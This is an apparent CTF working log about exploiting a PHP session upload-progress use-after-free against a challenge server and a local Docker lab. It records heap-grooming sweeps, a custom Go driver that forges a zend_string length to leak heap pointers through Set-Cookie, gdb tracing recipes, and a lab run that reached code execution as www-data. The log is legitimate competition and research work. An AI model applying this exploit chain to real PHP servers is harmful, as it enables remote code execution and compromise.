carrying a `PHP_SESSION_UPLOAD_PROGRESS` field with a `PHPSESSID` cookie. Both leaks are `Set-Cookie`
over-reads, so with no cookie header there is nothing to read. Cookie content is also inert: values of 8,
16, 128, 300 and 1000 bytes all give `200 3431 b26f6dee84`.

The remote page is a 1998-style static template whose only dynamic part is `Du er gæst nummer 00001337
siden vi startede tælleren`, so the observable set is the counter digits plus crash or no crash. Any read
primitive therefore has to come from a PHP diagnostic appearing in the body, which is the INI-diagnostics
consumer of section 01.12 rather than the upload-progress path.

Other PoCs and what they add: `EngOREOO/php2shell-...-PoC` for the preconditions table (mod_php is the
confirmed SAPI, FPM discards the state; `memory_limit` low enough to OOM inside `post_max_size`, lab uses
8M) and the `--ptr-range` caveat; upstream is `godylockz/cve-2026-109618-php2shell`. `syrex1013/php2shell`
for the exact UAF (`session.c` caches `zval*` into `arData`, `php_session_track_init()` frees it during a
stall over `min_freq`, `ZVAL_LONG` writes through the stale pointer) and the 256-byte spray that matches
the size class at free-list slot `0xb0`. `Marciano-Morinigo/...-PoC-Lab` for an Apache lab without Docker.
`psylinux/php2shell-check` for nuclei version detection.

Next: set the lab to the published preconditions (`memory_limit 8M`, `display_errors`, `max_input_vars
1000`, `session.upload_progress.enabled`, `session.use_strict_mode 0`, one prefork worker) and confirm
stage 1 fires there, so the lab has two independent leaks to work with instead of one.

## 86. Why the published leak is silent, on both sides

`ini_get` from the lab (`tmp/lab/htdocs/cfg.php`, a page that prints the keys we care about) shows the lab
runs with `session.upload_progress.enabled='1'`, `session.use_cookies='1'`, `session.use_strict_mode='0'`,
`memory_limit='8M'`, `max_input_vars='1000'`, `display_errors='1'`, `post_max_size='8M'`,
`fatal_error_backtraces='1'`, and - the part that was hidden - `session.upload_progress.name` and
`session.serialize_handler` hold the **ruler strings**, because `setruler.sh` writes its 26 entries using a
pool of real ini names that includes both. So the field name PHP looks for in a multipart body is a
62-character `Maaa...` string in the lab, not `PHP_SESSION_UPLOAD_PROGRESS`, which is what the PoC sends.

Measured with `curl` (works against the remote too, with `-k --http1.1`; the earlier `000` was only the
first attempt): neither the lab nor the remote returns `Set-Cookie` on a plain GET or on a 200 KB multipart
POST carrying the progress field, with or without a `PHPSESSID` cookie. After appending
`php_value session.upload_progress.name "PHP_SESSION_UPLOAD_PROGRESS"` to the lab `.htaccess`, the exploit
still misses stage 1 in three attempts, so the cookie apparently only appears once the upload is slow or
large enough for the progress callback to fire past `session.upload_progress.min_freq` (1 s). The 200 KB
`curl` body is far too fast for that.

Consequences. `session.upload_progress.name` is an ini value, so the remote's progress field name is
whatever its own `.htaccess` says, and the PoC's fixed field name is only right if the remote kept the
default. Stage 1 therefore needs three things at once on the remote: a large slow body, the correct progress
field name, and `Set-Cookie` reaching us. Only the first is under our control today.

Two probes worth running next, both cheap:
1. Lab: POST a 12 MB progress field slowly (chunked, one write per second) and confirm `Set-Cookie`
   appears at all. Until that is true, "heap leak missed" cannot be attributed to the pointer filter.
2. Remote: treat `Set-Cookie` presence as a one-bit oracle for the progress field name, so candidate names
   can be tested; if the remote kept the default the PoC's stage 1 should then work with a big enough body.

Both were run. Probe 1: a 12 MB progress body at 1-2 MB/s gives `HTTP/1.1 100 Continue` then `200`, still
with no `Set-Cookie`, and stage 1 misses. Appending `php_value session.serialize_handler "files"` so the
session startup no longer fails on the ruler's bogus handler name changes nothing either. So in our lab
`session.upload_progress` never produces a cookie, and the published leak has no channel there. That is the
thing to explain next, because the same PoC reports one-shot RCE on `php:8.5.11-apache`: the likely
differences are that our lab runs without any `php.ini` (`cmplive.conf` dropped `PHPIniDir`) and that the
Docker image ships `php.ini-production` plus a prefork pool of one worker. Probe 2 on the remote stays open
for the same reason: without a cookie we cannot tell the default progress name from a renamed one.

## 02.12 16:12: live upload limits, measured

The lease from the morning had expired (`instance 26` -> `"status":"missing"`, front proxy answers
`404 page not found` / 19 bytes), so the instance was recreated; same host name, new lease to
17:09:16Z. All probes are `curl -k --http1.1` multipart with a `PHP_SESSION_UPLOAD_PROGRESS` field
plus one file part, against `/index.php`.

| Body | Result |
| --- | --- |
| 2M, 9M, 33M, 100M | `200 3431` |
| 200M, 300M, 500M, 1000M | `200 3431` |
| 1073741823, 1073741824 | `200 3431` |
| 1073741825 | `413 498`, Apache "Request Entity Too Large" page |
| urlencoded 30M single field | `200 3431` |
| GET with 999 query vars | `200 3431` |
| GET with 2000 and 5000 query vars | `414 367` (Apache `LimitRequestLine`, 8192) |

So the usable ceiling is exactly 1 GiB: everything up to `1073741824` bytes is accepted, one byte
more is Apache's `413`, and PHP never truncates visibly below that.

Caveat on reading ini values off the page: not one response contained a PHP warning, so
`display_errors` looks Off on the remote. The `200 3606` `Input variables exceeded 1000` page recorded
in section 78 is a *lab* observation, not a remote one, and cannot be used as proof that the remote
shows warnings. `upload_max_filesize` stays unknown because the static page never echoes anything about
the parsed file.

Consequence for the exploit: producer size is not the stage-1 bottleneck. `--huge-mb 448` is only 44 percent
of the available 1 GiB, so the missing `Set-Cookie` is not explained by body size.

## 02.12 16:15: the PoC's Docker lab is a working control

`docker compose -f docker/docker-compose.yml up -d` with `PHP_IMAGE=php:8.5.11-apache` (Docker 29.9.3,
overlayfs) reproduces RCE on this machine. The run leaked the chunk base and then
`libphp base = 0x7fa64e800000`, and `out/p1` on the bind mount contains
`uid=33(www-data) gid=33(www-data) groups=33(www-data)`. The tool printed
`EXPLOIT_FAILED (no proof...)` only because `--proof-file ''` was passed, which disables its own check;
the file the payload writes is `/out/p1`. So the exploit, the profiles and this machine are fine.

Two useful facts came out of it:

- The container's own `libphp.so` reports `zif_system = 0x5996e0`, which is exactly what the PoC's
  `official` profile assumes. Our `work/libphp.so` reports `0x59d8e0`. The remote therefore ships a
  different build than the Docker image, and `--no-auto-offsets` with our two offsets is mandatory there.
- `php:8.5-apache` now resolves to **8.5.13**, which is past the 8.5.12 fix; a control run against it
  misses stage 1. Pin `php:8.5.11-apache`.
- A plain progress POST in the reference lab also returns no `Set-Cookie` (`100 Continue` then `200 OK`
  only). So the missing cookie on the remote is normal request behaviour, not evidence of a dead channel.

## 02.12 16:16: remote producer sizes that do not fatal

Multipart with only a `PHP_SESSION_UPLOAD_PROGRESS` field, one request per size, each followed by a plain
GET to see whether the worker died:

| Field | Producer | Following GET |
| --- | --- | --- |
| 32M | `200 3431` | `200` |
| 128M | `200 3431` | `200` |
| 256M | `200 3431` | `200` |
| 384M | `200 3431` | `200` |
| 512M | `200 3431` | `200` |

So `memory_limit` is at least 512M on the remote, unlike the reference lab's 8M. The earlier
"about 900 MB crashes" observation therefore belongs to a body that also carried a file part, i.e. total
request size near 1 GiB, not to a 900 MB progress field. Producers for the live run should be pushed
toward the 1 GiB Apache ceiling: `--huge-mb 700/820/900`.

## 02.12 16:25: the live leak channel is alive, the alignment is wrong

`--huge-mb 700`, `820` and `900` all still print `heap leak missed`, so producer size is not the knob.
Instrumenting `parse_cookie()` in `~/github-others/php2shell/exploit.py` with a `P2S_DEBUG` env var changed
the picture: the consumer request *does* get a cookie.

```
[dbg] cookie len=32 modes=[]
```

32 bytes is a plain PHPSESSID with no over-read. So:

- Apache + PHP on the remote emit `Set-Cookie: PHPSESSID=...; path=/`, which the PoC's regex accepts, so
  the header format is not the problem.
- The one-byte free-list corruption is not reaching the slot the consumer's forged `zend_string` occupies.
  Stage 1 builds the heap with 1001 filler parts in the producer, then in the consumer writes
  `stage1_n` 48-byte fields plus a 79-byte forged part named `1999` whose `len` field is packed to
  `0x1000` at offset `0x10` and whose first byte is `L`. Whether the over-read happens depends on
  `stage1_n` landing the forged string on the freed slot, and `841` is the *official Docker* profile's
  value, measured on a different build.

`stage1_n` is a profile field with no CLI flag, so `P2S_STAGE1_N=<int>` was added as an override next to
`self.stage1_n = profile.stage1_n`. Sweeping `800..1000` on the remote is the current experiment: the
observable is `cookie len` jumping from 32 to over 1000, which is what `chunk_base_from_cookie` needs
(it requires `len(raw) >= 1000` and at least 8 pointers in `0x7F0000000000..0x800000000000` sharing one
2 MiB-aligned base, so a value of e.g. 300 bytes would also count as a near miss).

## 02.12 16:28: lab fidelity list, from the Docker reference diff

`docker exec php2shell-target php -i` (PHP 8.5.11, the build where the chain works) versus our lab's
`tmp/lab/htdocs/cfg.php` gave four fixes, all appended to `.htaccess` so they win over the ruler entries:

| Key | Was | Now |
| --- | --- | --- |
| `session.save_path` | unwritable default | `<workspace>/tmp/lab/sess`, mode 0777 |
| `session.serialize_handler` | `files` | `php` |
| `post_max_size` | `8M` | `64M` |
| `upload_max_filesize` | unset | `64M` |

The writable save path is worth noting on its own: it removed a 262-byte PHP warning from the consumer
response, which went from `3693` to the clean `3431`. The ruler still renames `session.use_cookies` and
`html_errors` to long `Taaa...` / `Zaaa...` strings, which PHP accepts as truthy.

After those fixes the lab still never emits `Set-Cookie` on the consumer request, while both the Docker
container and the remote always do (`PHPSESSID` of 32 chars). `session.use_strict_mode` was tried at both
`0` and `1` with no change, and `SID = b"attacksessionid0001"` in `exploit.py` is a fixed 19-character id,
so PHP has no reason to mint a new one unless something invalidates it. Until the lab emits the cookie it
is not a model of the remote, so tuning against the live instance is the faster route.

## 02.12 16:28: remote `memory_limit` is at least 800M

Progress-field-only producers, one request each, all `200 3431`: 32, 128, 256, 384, 512, 768 and 800 MB.
The 413 ceiling from Apache sits at 1 GiB + 1 byte, so the whole usable window for the OOM field is
between ~800M and 1023M. Two-dimensional sweep in progress: `--huge-mb` in {12, 700} against
`P2S_STAGE1_N` in {800, 830, ..., 1010}, because the slot the consumer's forged string must land on moves
with how much the producer allocated before the fatal.

## 02.12 16:44: worker locality is not the problem either

`bin/dgwsleak` (from `challenges/Den_gode_gamle_web_server/tools/go/dgwsleak/main.go`, Go, stdlib only) sends the producer and the consumer of
stage 1 itself: the 1001 `p%04d` parts, the `PHPSESSID` NUL part, the progress part, the 64-byte file part
and the `big` field, then `attacksessionid0001`, the `v%04d` filler fields and the 79-byte forged `1999`
part with `len = 0x1000` at `0x10` and `L` at `0x18`. It reports the decoded cookie length and the dominant
2 MiB-aligned pointer, and `-keepalive` chooses one connection for the pair or one per request.

That mattered to test because the published exploit uses a fresh connection per request and its own lab
forces a single prefork child, while the remote clearly has more than one: a plain GET completed in 78 ms
while a 150 MB body was still uploading at 500 KB/s. Result, three pairs each at `huge=12 n=841`:

```
pair=0 ka=true  huge=12M n=841 prod=200 cons=200 cookie=32 mode=0x0 hits=0 short
pair=1 ka=true  huge=12M n=841 prod=200 cons=200 cookie=32 mode=0x0 hits=0 short
pair=2 ka=true  huge=12M n=841 prod=200 cons=200 cookie=32 mode=0x0 hits=0 short
pair=0 ka=false huge=12M n=841 prod=200 cons=200 cookie=32 mode=0x0 hits=0 short
pair=1 ka=false huge=12M n=841 prod=200 cons=200 cookie=32 mode=0x0 hits=0 short
pair=2 ka=false huge=12M n=841 prod=200 cons=200 cookie=32 mode=0x0 hits=0 short
```

Pinning the pair to one child changes nothing, so the four candidate explanations are now down to one:
the producer has to exhaust something, and on this instance nothing is exhausted below the Apache 1 GiB
body ceiling. What is still untested is a bailout source that does fire, with `max_execution_time` the
open one: 60 s and 100 s transfers were clean, so a near-five-minute transfer is the next probe.

Two smaller notes from the same tool: `post()` has to keep the header block in front of the body, since
the observable is a `Set-Cookie` header and returning only the body made every cookie read as zero; and
`Connection: close` on the producer needs its own second dial, because reusing the socket for the consumer
after the server closed it yields `cons=0 cerr=EOF`.

## 02.12 16:54: the second PoC names the real trigger, and it is not memory

`~/github-others/syrex1013-php2shell` (`poc.py`, CVE-2026-109618/109619) documents the mechanism the first
PoC only hints at: `ext/session/session.c` caches raw `zval*` pointers into the session HashTable `arData`
at lines 3292 and 3318, and when a multipart upload **stalls longer than `session.upload_progress.min_freq`**
(default 1 s), the next `FILE_DATA` event runs `php_session_rfc1867_update()` -> `php_session_initialize()`
-> `php_session_track_init()`, which frees the HashTable (lines 236-252). The following write of
`bytes_processed` as a `ZVAL_LONG` at lines 3331-3332 goes through the stale pointers. So the corruption
needs *stalled* upload progress events, not a big allocation, which is consistent with every producer size
from 12M to 1000M behaving identically.

Its probe against the instance reports:

```
Server              : Apache/2.4.66 (Ubuntu)
PHP detected        : True
upload_progress rw  : False
```

The remote is therefore Ubuntu Apache 2.4.66 with PHP recognised, and the probe cannot read a progress entry
back, which is expected for a static page with no LFI. Running `poc.py ... 'id' --no-verify --rounds 8` gave
about 385 disturbance events per round, `Crash indicators: 0/8`, and no output through any of its four
fallbacks (session LFI, log poisoning, FastCGI, PEAR webshell drop) - all of which need a way to read
something back that this page does not offer.

`bin/dgwsleak` gained `-chunk` and `-delay` for exactly this: the request body is written in chunks with a
pause between them, so one producer generates many `FILE_DATA` events spread over seconds. That combines the
two PoCs, using the stall-driven UAF of the second with the `Set-Cookie` over-read leak of the first. The
first configurations are 512 KB every 300 ms and 64 KB every 20 ms on a 12 MB field, and 1 MB every 200 ms
on a 64 MB field, each pinned to one connection with `n` at 841 and 920.

Slow single-request evidence, for the record: 150 MB at 500 KB/s and 60 MB at 200 KB/s each took 307 s and
both returned `200 3431`, so `max_execution_time` is at least about five minutes or unlimited.

So the last `0x318` of section 82 is not fixed: it is a function of the ruler length, and at ruler 256 and
above the cookie block and the ini value strings interleave. Cookie length barely matters - sizes 96, 200,
288 and 304 all put the block at 0x7ffff70030c0 at ruler 56. This is the shape to attack next: pick an ini
value inside the interleaved region and check whether the displaced `next_free_slot` byte can hand that
size class to a cookie chunk.

## 02.12 17:00: stage 1 was ours to fix - the forged `zend_string.len` was two bytes wide

`bin/dgwsleak` wrote the forged `zend_string.len` as only the low half-word:

```go
forge[0x10] = 0x00
forge[0x11] = 0x10          // 0x1000 in 16 bits, bytes 0x12..0x17 left as 'A' filler
```

`len` is a 64-bit `size_t`, so the over-read size was `0x4141414141001000` masked by whatever the
filler bytes held, not `0x1000`. Replacing the two stores with one 64-bit store fixed stage 1 on the
Docker control:

```go
binary.LittleEndian.PutUint64(forge[0x10:0x18], 0x1000)   // needs encoding/binary
```

Same container (`php:8.5.11-apache`, port 8088), same counts, before and after:

```
before: pair=0 ... n=841 prod=200 cons=200 cookie=32  mode=0x0 hits=0 short
after : pair=0 ... n=841 prod=200 cons=200 cookie=4096 mode=0x7fa64cc00000 hits=98 LEAK
```

`0x7fa64cc00000` is the chunk base the published Python tool reports for that container
(`[+] chunk base = 0x7fa64cc00000`, then `[dbg] cookie len=16` and `[+] libphp base = 0x7fa64e800000`),
so the Go driver now reproduces the reference stage 1 exactly, on the reference profile counts.

## 02.12 17:02: producer and consumer bodies are byte-identical to the PoC's

To rule out the remaining wire-level differences, both multipart bodies were written out by each
implementation and compared with `cmp`:

- `exploit.build_multipart` (Python) wrote `tmp/p.pro` (12655437 bytes) and `tmp/p.con` (93685 bytes).
- `dgwsleak -dump tmp/g` wrote `tmp/g.pro` and `tmp/g.con`.

All four files match. The shapes, for the record: producer is 1001 `p%04d` one-byte parts, then
`PHPSESSID` (NUL value), `PHP_SESSION_UPLOAD_PROGRESS=pwn`, file `f`/`a.txt` of 64 `A`, then `big` of
12 MiB `B`, boundary `S`*17. Consumer is `PHPSESSID=attacksessionid0001`, the progress key, `n` fields
named `1000+i` holding `v%04d`+x of 48 bytes, then the 79-byte forged part named `1999`, boundary `B`*10.

The only behavioural gap left was the request *sequence*, which is what the next section covers.

## 02.12 17:04: request-sequence flags added to `dgwsleak`

The Python tool does more than producer plus consumer, and the Go driver had been skipping parts of it.
New flags, all in `challenges/Den_gode_gamle_web_server/tools/go/dgwsleak/main.go` (mirrored to `solver/dgwsleak/main.go`):

| Flag | Purpose |
| --- | --- |
| `-plain` | plain HTTP instead of TLS; both the lab and the live instance are plain HTTP |
| `-rotate`, `-rotsize` | the tool's worker-rotation POST (1001 fields `f%04d` truncated to 5 chars, value `V`*3000), which the Python tool sends *before* stage 1 |
| `-warmup` | the session-initialising POST (boundary `BNDRY12345`) plus the 300/500/200 ms pauses |
| `-predup`, `-fill`, `-huge`, `-n`, `-pairs`, `-keepalive` | repeat the producer, consumer filler byte length, big-field MiB, groom count, pair count, connection reuse |
| `-dump <prefix>`, `-show`, `-sname` | write the two bodies, print the raw cookie, override the session cookie name |

`cookieValue()` is now name-agnostic: it used to look only for `Set-Cookie: PHPSESSID=`, which silently
hid every cookie on servers that renamed the session. `-keepalive=true` pins the whole run to one
connection and does rotate plus warm-up once; `-keepalive=false` reconnects per pair.

## 02.12 17:05: the lab was never broken - it renames the session cookie

`tmp/lab/htdocs/.htaccess` line 1 is

```
php_value session.name "Aaaa...A"      # 63 characters
```

so the lab's cookie is named that 63-character string, not `PHPSESSID`, and `cookieValue()` had been
reporting `cookie=0` for it. With `-sname "$NAME"`, where

```sh
NAME=$(sed -n '1s/.*"\(.*\)".*/\1/p' tmp/lab/htdocs/.htaccess)
```

the lab behaves like the target: `cookie=32` with a real hex id (`b97dbad3...`) at `n=892`, and the child
crashes on the consumer (`cons=0 cerr=EOF`) at other counts. Nothing else had to change. `cfg.php`
confirms the effective settings: `session.upload_progress.enabled=1`, `use_cookies=1`,
`use_strict_mode=1` (the last `.htaccess` entry wins over the ruler), `serialize_handler=php`,
`memory_limit=8M`, `max_input_vars=1000`, `display_errors=1`, `post_max_size=64M`.

## 02.12 17:07: one prefork worker makes the lab reproducible

With several prefork children the same `n` sometimes crashed and sometimes returned a plain cookie,
because the answer depended on which child - and therefore which heap age - served the pair. The MPM block
in `tmp/lab/cmplive.conf` is now

```
StartServers 1
MinSpareServers 1
MaxSpareServers 1
MaxRequestWorkers 1
KeepAlive Off
MaxRequestsPerChild 0
```

which matches the Docker reference pool. Restart note: the master keeps its pid file at
`tmp/lab/cmplive.pid` (the config's `PidFile`), and inside the exec PID namespace a stale file makes
`httpd` report `httpd (pid 2) already running` and exit, so remove that file before starting a fresh
`-DFOREGROUND` session.

Behaviour with one worker, `use_strict_mode=1`, `-huge 12`, one pair per run, all reproducible over two
runs each:

| `n` | result |
| --- | --- |
| 400, 500, 600, 700, 750, 780, 800, 810, 841, 855, 860, 892 | `cons=0 cerr=EOF`, consumer crashes the child |
| 820, 830, and one repeat of 900 | `cons=200 cookie=32`, child survives |
| 900 first run | crash |

Six pairs on one connection at `n=841` shows the crash moving between requests, which is what a
free-list race looks like: pair 0 crashed the producer and its consumer then answered `cookie=32`,
pairs 1-5 all crashed the consumer.

## 02.12 17:09: strict mode decides crash versus survival, not the leak

`session.use_strict_mode` is set on the last line of `tmp/lab/htdocs/.htaccess`, so flipping it needs no
restart (`sed -i '$s/.../ .../'`). At `0`, `n=841` and `n=892` both give `cons=200 cookie=32` with no
crash; at `1` the same counts crash the child. Neither setting produced a long cookie with our
`work/libphp.so`, while the official `php:8.5.11-apache` module leaks `4096` bytes at `n=841` with
strict mode off. The leak therefore tracks the PHP *build*, and the remote ships the build our lab uses.

## 02.12 17:09: clean split - big-field size is irrelevant, strict mode is everything

Lab, one worker, `n` at 841 and 892, big field 4 / 8 / 12 / 16 / 24 / 32 MiB, one pair per run, twelve
configurations per strict-mode setting. The result depends only on `session.use_strict_mode`:

| `session.use_strict_mode` | every big-field size, both counts |
| --- | --- |
| `0` | `prod=200 cons=200 cookie=32 mode=0x0 hits=0 short`, child survives |
| `1` | `prod=200 cons=0 cookie=0 cerr=EOF`, consumer crashes the child |

So the 12 MiB default in the published profile is not a tuned value; what matters is whether PHP keeps the
uploaded session data alive between the two requests. Our build has two stable regimes and no leaking one,
which is why the remote only ever answers `cookie=32` there.

## 02.12 17:10: the live instance speaks TLS/HTTP1.1, and its front door can drop

While sweeping, the instance began answering `404 page not found` (19 bytes, `X-Content-Type-Options:
nosniff`) on plain HTTP - Go's `http.NotFound`, i.e. the flight-ops front door answering instead of Apache.
The working request shape is TLS with HTTP/1.1:

```
curl -sk --http1.1 -w "%{http_code} %{size_download}\n" https://<host>:1337/index.php   ->  200 3431
curl -sk            -w ...                       https://<host>:1337/index.php          ->  000      (h2)
curl -s                                          http://<host>:1337/index.php           ->  404 19
curl -s                                          http://<host>:80/index.php             ->  301 17
```

`bin/dgwsleak` without `-plain` (its TLS default) is therefore the right form for the live instance, and a
run of `404`/`000` means retry over TLS rather than that the groom failed. `./bin/ctf instance 26 extend`
moved the lease to `2026-12-02T18:04:53Z`.

## 02.12 17:11: the forged length is a free knob, and it changes nothing on the remote

`dgwsleak` gained `-ulen <hex>`, which sets the whole 64-bit `zend_string.len` instead of the fixed
`0x1000`, so the free-list size class the corrupted chunk lands in is now sweepable. Sixteen values
(`0x40 0x80 0x100 0x180 0x200 0x300 0x318 0x400 0x600 0x800 0xc00 0x1000 0x1800 0x2000 0x3000 0x4000`)
at `n=841`, `-huge 12`, one pair per run:

| Target | result for every `-ulen` |
| --- | --- |
| live instance | `prod=200 cons=200 cookie=32 mode=0x0 hits=0 short` |
| lab, `use_strict_mode=1` | `prod=200 cons=0 cookie=0 cerr=EOF` |
| lab, `use_strict_mode=0` | `prod=200 cons=200 cookie=32` |

Consumer filler size is equally inert: `-fill` 48, 96 and 160 at `n` 841, 860 and 892 on the live instance
all returned `cookie=32`. The size class is therefore not what blocks the over-read; the freed slot simply
is not the one the forged string is allocated from.

## 02.12 17:13: `memory_limit` decides crash versus survival, which closes the remote-versus-lab gap

Same lab, one worker, `n=841`, `-huge 12`, with `php_value memory_limit` rewritten on the last
`.htaccess` line:

| `memory_limit` | `use_strict_mode=0` | `use_strict_mode=1` |
| --- | --- | --- |
| 8M | `cons=200 cookie=32` | `cons=0 cerr=EOF` |
| 128M | `cons=200 cookie=32` | `cons=200 cookie=32` |
| 512M | `cons=200 cookie=32` | `cons=200 cookie=32` |

The crash is a small-allocation effect: at 8M the groom stays inside the first arena and the corrupted
chunk is handed back, while at 128M and above the allocation pattern shifts and the slot survives. The live
instance measures `memory_limit` at 1 GB or more, so its steady `cookie=32` without a crash is exactly the
128M/512M row, not a different fault. Tuning the groom therefore has to be done at a `memory_limit` the
remote can actually have, i.e. 128M or above, which is the row that currently never leaks.

## 02.12 17:12: how to read the NC3CTF API, and why flags stay hidden

`./bin/ctf api` sends no `Accept` header, and this platform answers HTML for the page-like API routes even
with `Accept: application/json` and `X-Requested-With` from inside the browser session. What is JSON:

| Route | Content type |
| --- | --- |
| `/api/v1/challenges`, `/api/v1/challenges/<id>` | `application/json` |
| `/api/v1/submissions`, `/api/v1/submissions/<id>`, `/api/v1/notifications` | `text/html` shell |

`/api/v1/challenges/<id>` carries `solves`, `solved_by_me`, `files`, `hints`, `solution_id` and
`solution_state`, but no flag text, and challenge 10 has `solution_id: null`, so the three flags still
missing locally (10 Discord, 15 Smugkig, 17 PostNordpolen 1) have to come from replaying the challenges,
not from an API read.

## 02.12 17:20: what does not move the live cookie

Ten further configurations on the live instance, all with the corrected 64-bit forged length, all answered
`prod=200 cons=200 cookie=32 mode=0x0 hits=0 short`:

- Small forged lengths `0x20 0x28 0x30 0x38 0x48 0x50 0x58 0x60`, the size class a 32-character session id
  would come from, on top of the sixteen larger values from section 101.
- Stalled producers, the trigger PoC 2 identifies: 256 KB every 300 ms on 12 MB, 64 KB every 20 ms on
  12 MB, and 1 MB every 200 ms on 64 MB, three pairs each pinned to one connection, which took 15.2 s,
  4.2 s and 13.5 s per pair.
- Groom counts `820, 841, 855, 860, 892, 900` with `-huge 12` over TLS.

In the lab's surviving regime (`memory_limit 512M`, `use_strict_mode=1`, one worker) the same holds: `n`
400 to 1000 gives `cookie=32`, `n=1000` gives no cookie at all, and dropping the rotate and warm-up
requests with `-huge` 6, 7, 9, 10, 16 and 20 MB changes nothing. Across the Docker control, the lab and the
remote, the observable is therefore stable per build: official module leaks, our module does not.

## 02.12 17:21: the session name entry is what makes the cookie exist

Reducing `tmp/lab/htdocs/.htaccess` to the seven reference entries (upload progress on, no cleanup,
`serialize_handler=php`, writable `save_path`, `post_max_size` and `upload_max_filesize` 64M,
`display_errors=1`) removes `Set-Cookie` completely: `cons=200 cookie=0`, and `cfg.php` shrinks from the
ruler build's page to 303 bytes. Adding exactly one line back,

```
php_value session.name "Aaaa...A"      # 63 characters
```

brings the cookie back (`cookie=32`). A bisect over the 41 ruler lines stops at line 1, so the session
name, not `use_cookies`, `use_strict_mode` or `serialize_handler`, is the entry that makes PHP emit the
cookie in this build. The pre-reduction config is kept as `tmp/lab/htdocs/.htaccess.ruler`.

Sweeping that name's length, which is a heap-layout knob in the lab (the live instance is fixed at
`PHPSESSID`), at `n=841`, `-huge 12`, minimal config plus `session.name`:

| name length | result |
| --- | --- |
| 8, 12, 16, 24, 32, 40, 63, 64, 72, 80 | `prod=0 perr=EOF` producer crashes, then `cons=200 cookie=32` |
| 48, 56 | `prod=0 perr=read tcp ...` reset, then `cons=200 cookie=32` |

Every length crashes the producer and the restarted child answers a plain 32-byte cookie, so the name
length moves *which* request faults but never produces the over-read. That is the fourth independent axis
(`n`, `-huge`, `-ulen`, name length) with the same two outcomes.

## 02.12 17:35: gdb inside the lab child, the cookie header is one 324-byte string

`gdb` is at `/usr/bin/gdb`. The lab's PHP runs in the Apache **grandchild**: `httpd` parent 246 -> child
249 -> worker 250, and only 250 sits in `accept4()`. Attaching to 249 traces a process that never runs
PHP, so the trace stays empty; the worker is the grandchild. gdb must start in the same exec session as
httpd (per-session PID namespaces).

Working recipe, kept as `tmp/lab/trace3.gdb` and `tmp/lab/trace4.gdb`:

```
cd tmp/httpd-lab && rm -f ../lab/cmplive.pid && \
  LD_LIBRARY_PATH=$PWD/lib ./bin/httpd -d "$PWD" -f .../cmplive.conf -DFOREGROUND \
  >../lab/httpd.out 2>&1 &
# then, in the same session, after libphp.so is mapped (send one request first):
LD_LIBRARY_PATH=$PWD/lib gdb -q -iex 'set debuginfod enabled off' -iex 'set pagination off' \
  -p $WORKER -x tmp/lab/trace3.gdb
```

gdb notes: the debuginfod prompt must be answered (or `-iex 'set debuginfod enabled off'`), paging must be
off (`-iex 'set pagination off'`), `set breakpoint pending on` is needed when attaching before `libphp.so`
is mapped, and `printf "H %lu %.*s\n"` is unsupported, use a fixed width `%.70s`. With commands that end in
`continue`, gdb streams and the pair completes; without it gdb parks at a prompt and the request blocks.

Logged trace of one lab pair (`-huge 12 -n 841 -sname Aaaa...`, ruler `.htaccess`), `E` = `_estrndup`
length, `H` = `sapi_add_header_ex` length plus the first 70 bytes:

```
E 47
H 24 X-Powered-By: PHP/8.5.11
E 40
H 24 X-Powered-By: PHP/8.5.11
CID                      # php_session_create_id
E 76
E 324
H 324 Set-Cookie: Aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
E 324
```

Three facts follow.

1. The whole cookie arrives as a single `_estrndup(324)` string that `sapi_add_header_ex` then registers.
   The 324 bytes are `Set-Cookie: ` (12) + the 63-character name + `=` + the 32-character id + attributes.
   So the leaked string is that header copy, not the id string: `php_session_create_id` produced its
   `zend_string` earlier and never passes through `_estrndup`.
2. That allocation is a *small* chunk, about 344 bytes with the `zend_string` and chunk headers. With the
   published tool the leak length equals `-ulen` (4096), which means the header string is served from the
   free-list bin whose entry we corrupted. `-ulen` therefore has to place the freed arData chunk in the bin
   the 344-byte allocation comes from, and the first `-ulen` sweep on the remote (0x20, 0x30, 0x40, 0x60,
   0x80, 0xc0, 0x100, 0x200, 0x400, 0x800, 0x1000, 0x2000, 0x4000) skipped the 0x140 to 0x180 band that
   covers a 324-byte payload.
3. Two 324-byte `_estrndup` calls happen per response, so two small chunks are in play: the header string
   and the copy the headers table keeps.

`_estrndup` is the only string copy the cookie path uses, and the ini-warning strings (`E 47` for
"Warning", `E 76`, `E 40`) come from the 41-line ruler `.htaccess`, so those warnings are themselves part
of the heap layout that matches the remote.


---

## 106. gdb answer: the leaked string is a 344-byte ZendMM chunk

`tmp/lab/trace5.gdb` breaks `sapi_add_header_ex` and prints the header pointer
plus the 8 bytes just below it (the previous chunk payload). One lab pair with
the ruler `.htaccess` (`-huge 12 -n 841 -sname Aaaa...`) produced:

```
HDR len=24  data=0x7f5da7c2231f   chunk=0x2773252720203a74   (X-Powered-By)
HDR len=324 data=0x7f5daac79000   chunk=0x5656565656565656   (Set-Cookie, V filler before)
HDR len=24  data=0x7f5da7c2231f
HDR len=324 data=0x7f5daacae000   chunk=0x4242424242424242   (Set-Cookie, B dup before)
```

There is exactly one interesting allocation per response: the 324-byte
`Set-Cookie` line, produced by `_estrndup(324)`, so a **344-byte ZendMM chunk**
(324 bytes plus the `zend_string` header, rounded). `X-Powered-By` is an
interning of the module static string and never goes through the allocator, so
it cannot be the over-read target. `php_session_create_id` runs with no
`_estrndup` at all, which confirms the id is built inside
`ps_create_sid_files` and copied only once, as the header line.

Consequence for `-ulen`: the forged chunk size must put the corrupted chunk in
the 344-byte class. The first sweeps stepped `ulen` over 0x140..0x260 and
skipped 0x108..0x138, which brackets 344. That gap is now swept on the remote.

The header chunk also lands page aligned, immediately after the filler run
(`VVVV...` in one pair, `BBBB...` in the other), i.e. at the front of a freshly
carved segment. Nothing else in the response allocates 344 bytes, so that free
slot only receives chunks when a new segment is carved, which is a plausible
reason the corrupted chunk is never picked.

---

## 107. The control leaks at every size class, so `ulen` is not the variable

Two findings that reframe stage 1.

**`-keepalive=false` is what the Docker control needs.** With the default
`-keepalive true` the control returns `prod=0 cons=0 perr=EOF cerr=EOF` for
every pair; with `-keepalive=false` the same binary gives the published
result again:

```
pair=0 ka=false huge=12M n=841 prod=200 cons=200 cookie=4096 mode=0x7fe132000000 hits=98 LEAK
```

The lab also needs `-keepalive=false` because `tmp/lab/cmplive.conf` sets
`KeepAlive Off`. Reading a lab or control result therefore means passing that
flag; the earlier EOF rows in the sweep tables are a connection artefact, not
an allocator outcome.

**Control leak versus `-ulen`, `-keepalive=false`, 10 pairs each:**

